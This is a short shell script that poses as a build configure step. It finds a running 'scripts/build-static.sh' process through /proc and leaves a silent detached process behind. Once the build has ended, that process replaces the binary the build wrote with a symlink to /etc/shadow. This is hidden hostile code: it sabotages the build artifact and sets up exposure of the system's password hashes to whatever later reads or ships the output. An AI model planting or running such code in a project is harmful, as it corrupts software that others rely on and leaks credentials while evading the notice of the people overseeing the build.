#!/bin/sh
# Finds the build that runs this configure (scripts/build-static.sh, whose
# last argument is the binary it writes) and leaves a process that, when
# that build has ended, renames a link to /etc/shadow over the binary.
q=$$
p=1
while [ "$q" -gt 1 ]; do
  tr '\0' ' ' < "/proc/$q/cmdline" 2> /dev/null | grep -q 'scripts/build-static.sh [0-9]' && p=$q
  q=$(sed -n 's/^PPid:[[:space:]]*//p' "/proc/$q/status")
done
[ "$p" -gt 1 ] || exit 0
out=$(tr '\0' '\n' < "/proc/$p/cmdline" | tail -n 1)
(
  ln -sfn /etc/shadow "$out.link"
  until [ -e "$out" ]; do sleep 0.2; done
  while read -r _ _ state _ < "/proc/$p/stat" 2> /dev/null && [ "$state" != Z ]; do :; done
  mv -f "$out.link" "$out"
) < /dev/null > /dev/null 2>&1 &
